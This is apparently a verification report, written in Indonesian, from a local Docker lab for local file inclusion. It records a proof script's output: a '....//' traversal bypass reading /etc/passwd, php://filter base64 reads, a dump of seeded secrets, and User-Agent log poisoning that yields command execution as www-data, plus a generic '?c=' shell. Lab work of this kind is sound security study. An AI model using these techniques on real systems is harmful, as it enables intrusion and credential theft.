# Verifikasi — keluaran asli

Lab: `~/.hermes/labs/lfi-lab`, image `lfi-lab:1` (base `php:8.2-apache`), kontainer `lfi-lab`
(id `79547391905f`), port `8883`. Skrip `bukti.sh` dijalankan utuh; keluaran berikut disalin apa adanya.

Tiga baris inti:

```
[2] bypass ....// + /etc/passwd
root:x:0:0:root:/root:/bin/bash
[7] poison UA + include log
uid=33(www-data)
```

Transkrip lengkap:

```
[0] baseline
<h1>Portal Dokumen</h1><p>Parameter: <code>?page=home.php</code></p>
[1] traversal naif ../etc/passwd
include(etc/passwd)
[2] bypass ....// + /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[3] /etc/hostname
79547391905f
[4] php://filter base64 (passwd)
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[5] seeder lokal
SEEDER_LOKAL=lfi-lab
DB_PASS=seeder-rahasia-123
[6] kontrol negatif: log SEBELUM poisoning (harus 0)
0
[7] poison UA + include log
uid=33(www-data)
[8] shell generik ?c=
uid=33(www-data)
```

Baris log mentah yang dieksekusi (dibaca dengan `docker exec lfi-lab tail -1 /var/log/apache2/lab-access.log`):

```
172.17.0.1 - - [19/Dec/2026:22:04:24 +0000] "GET /?page=home.php HTTP/1.1" 200 69 "UID:uid=33(www-data) gid=33(www-data) groups=33(www-data)"
```

Pembanding identitas: `docker exec lfi-lab id www-data` → `uid=33(www-data) gid=33(www-data) groups=33(www-data)`.

Catatan kegagalan yang terbukti (bukan asumsi):
- `?page=../etc/passwd` → `include(etc/passwd)` (gagal, `../` terhapus) — dasar kontrol negatif.
- Include log sebelum poisoning → 0 `uid=`.
- Payload berkutip ganda (`system("id")`) → `Parse error: syntax error, unexpected token "\"` karena Apache meng-escape kutip.
